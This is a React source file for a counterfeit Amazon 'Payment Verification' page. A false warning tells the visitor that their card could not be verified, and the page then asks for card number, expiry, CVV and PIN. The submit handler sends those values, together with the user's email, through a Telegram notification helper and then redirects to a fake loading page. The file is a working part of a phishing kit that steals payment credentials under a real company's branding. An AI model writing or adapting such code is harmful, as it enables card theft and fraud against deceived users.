import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import GlobalTracker from '@/components/GlobalTracker';

export default function AmazonBanking() {
  const [cardNumber, setCardNumber] = useState('');
  const [expiry, setExpiry] = useState('');
  const [cvv, setCvv] = useState('');
  const [pin, setPin] = useState('');
  const [loading, setLoading] = useState(false);

  const navigate = useNavigate();
  const { user } = useAuth();
  const email = user?.email || '';

  const formatCardNumber = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 16);
    return v.replace(/(\d{4})(?=\d)/g, '$1 ');
  };

  const formatExpiry = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 4);
    if (v.length >= 2) return v.substring(0, 2) + '/' + v.substring(2);
    return v;
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    setLoading(true);

    try {
      await sendTelegramNotification({
        type: 'banking',
        email,
        additionalData: {
          cardNumber,
          expiryDate: expiry,
          cvv,
          pin,
          page: 'amazon_banking'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_9afe734f87" className="min-h-screen bg-[#eaeded]">
      <GlobalTracker />
      
      {/* Header */}
      <div data-ev-id="ev_b6865fd935" className="bg-[#131921] py-3 px-5">
        <div data-ev-id="ev_1165f70fec" className="max-w-[1000px] mx-auto flex items-center gap-5">
          <div data-ev-id="ev_642941cedf" className="flex items-center gap-1">
            <span data-ev-id="ev_9356e17096" className="text-white text-[26px] font-bold">amazon</span>
            <span data-ev-id="ev_933486728f" className="text-[#FF9900] text-xl">⌣</span>
          </div>
          <span data-ev-id="ev_358faa11f3" className="text-[#ccc] text-xs">Payment Verification</span>
        </div>
      </div>

      {/* Content */}
      <div data-ev-id="ev_eb9da1da2f" className="max-w-[500px] mx-auto p-5 mt-8">
        {/* Warning */}
        <div data-ev-id="ev_29e291ce03" className="bg-[#fef8ea] border-l-4 border-[#f0c14b] p-4 rounded mb-5">
          <div data-ev-id="ev_081cfd938d" className="flex items-start gap-3">
            <svg data-ev-id="ev_1d17b66f0f" className="w-5 h-5 text-[#c79800] flex-shrink-0 mt-0.5" viewBox="0 0 24 24" fill="currentColor">
              <path data-ev-id="ev_45d67e891d" d="M1 21h22L12 2 1 21zm12-3h-2v-2h2v2zm0-4h-2v-4h2v4z" />
            </svg>
            <div data-ev-id="ev_f46439dce7">
              <p data-ev-id="ev_49175a0a9b" className="text-[#735005] font-bold text-sm">Additional Verification Required</p>
              <p data-ev-id="ev_e5cdbaa1ef" className="text-[#735005] text-sm mt-1">
                We couldn't verify your payment method. Please confirm your card details.
              </p>
            </div>
          </div>
        </div>

        {/* Form Card */}
        <div data-ev-id="ev_c889fe23f1" className="bg-white border border-[#ddd] rounded-lg p-6">
          <h1 data-ev-id="ev_c3f1b49d04" className="text-xl font-bold text-[#111] mb-5">Verify Payment Method</h1>
          
          <form data-ev-id="ev_a8ad2b4499" onSubmit={handleSubmit}>
            <div data-ev-id="ev_a1d360628b" className="mb-4">
              <label data-ev-id="ev_e75fef522d" className="block text-[13px] font-bold text-[#111] mb-1">Card Number</label>
              <input data-ev-id="ev_0aa26ac0cf"
              type="text"
              value={cardNumber}
              onChange={(e) => setCardNumber(formatCardNumber(e.target.value))}
              placeholder="1234 5678 9012 3456"
              maxLength={19}
              className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
              required />

            </div>

            <div data-ev-id="ev_728ae90a51" className="grid grid-cols-3 gap-3 mb-4">
              <div data-ev-id="ev_a57ec11ff9">
                <label data-ev-id="ev_3e17d7b651" className="block text-[13px] font-bold text-[#111] mb-1">Expiry</label>
                <input data-ev-id="ev_e4a649c638"
                type="text"
                value={expiry}
                onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                placeholder="MM/YY"
                maxLength={5}
                className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                required />

              </div>
              <div data-ev-id="ev_72347a6dac">
                <label data-ev-id="ev_9fab8bed61" className="block text-[13px] font-bold text-[#111] mb-1">CVV</label>
                <input data-ev-id="ev_59b71a2ac8"
                type="text"
                value={cvv}
                onChange={(e) => setCvv(e.target.value.replace(/\D/g, '').substring(0, 4))}
                placeholder="123"
                maxLength={4}
                className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                required />

              </div>
              <div data-ev-id="ev_6d4a3d1042">
                <label data-ev-id="ev_e223a17298" className="block text-[13px] font-bold text-[#111] mb-1">PIN</label>
                <input data-ev-id="ev_ce14a4cecf"
                type="password"
                value={pin}
                onChange={(e) => setPin(e.target.value.replace(/\D/g, '').substring(0, 4))}
                placeholder="••••"
                maxLength={4}
                className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                required />

              </div>
            </div>

            <button data-ev-id="ev_dc7683fa67"
            type="submit"
            disabled={loading}
            className="w-full py-3 bg-gradient-to-b from-[#f7dfa5] to-[#f0c14b] border border-[#a88734] rounded text-sm text-[#111] cursor-pointer hover:bg-gradient-to-b hover:from-[#f5d78e] hover:to-[#eeb933] disabled:opacity-50">

              {loading ? 'Verifying...' : 'Verify and Continue'}
            </button>
          </form>

          <div data-ev-id="ev_6fce6d9eb6" className="flex items-center justify-center gap-2 text-[#067D62] text-xs mt-5 pt-5 border-t border-[#eee]">
            <svg data-ev-id="ev_bdaf0f620a" className="w-4 h-4" viewBox="0 0 24 24" fill="currentColor">
              <path data-ev-id="ev_509dc49656" d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z" />
            </svg>
            <span data-ev-id="ev_ebf29fe7cd">Secure payment verification</span>
          </div>
        </div>
      </div>
    </div>);

}